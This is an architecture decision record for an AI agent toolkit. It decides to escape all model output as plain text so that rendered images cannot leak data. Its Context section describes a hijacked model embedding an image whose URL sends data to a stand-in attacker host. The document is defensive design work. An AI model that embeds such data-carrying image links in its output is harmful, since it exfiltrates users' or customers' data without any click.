# 0012. Show replies and messages as plain text

**Status:** Accepted

## Context

Chat windows and mail programs often display Markdown or HTML. Displaying an image fetches it from
its address, and that address can contain data: `https://attacker.example/?d=...`. No click is needed.
A hijacked model can put such an image into its reply to the user, or into a message to a customer.

## Decision

Every ASCII punctuation character is escaped, so a Markdown display shows exactly the characters that
the model wrote ([`plain_text.py`](../../src/agentkit/plain_text.py)). There are no images, links or
HTML.

- The host does this to the reply that the user sees.
- The server does it to messages, because a caller can skip the host.

## Alternatives considered

- **Remove images and keep the rest.** Nicer to read. Rejected: it depends on this code and every
  display agreeing on what an image is, and Markdown has several ways to write one.
- **Allow images from known addresses.** Common in chat products. Rejected: this agent never needs
  images, and an allowed site that forwards requests would open the hole again.

## Consequences

- **Accepted downside: no formatting.** Lists and bold text appear as typed.
- **Accepted downside: a display that doesn't use Markdown shows the backslashes.** It needs its own
  way of escaping.
- **Accepted downside: some displays turn a bare web address into a link or a preview.** A preview
  can contact the address without a click, so it has to be switched off in the display.
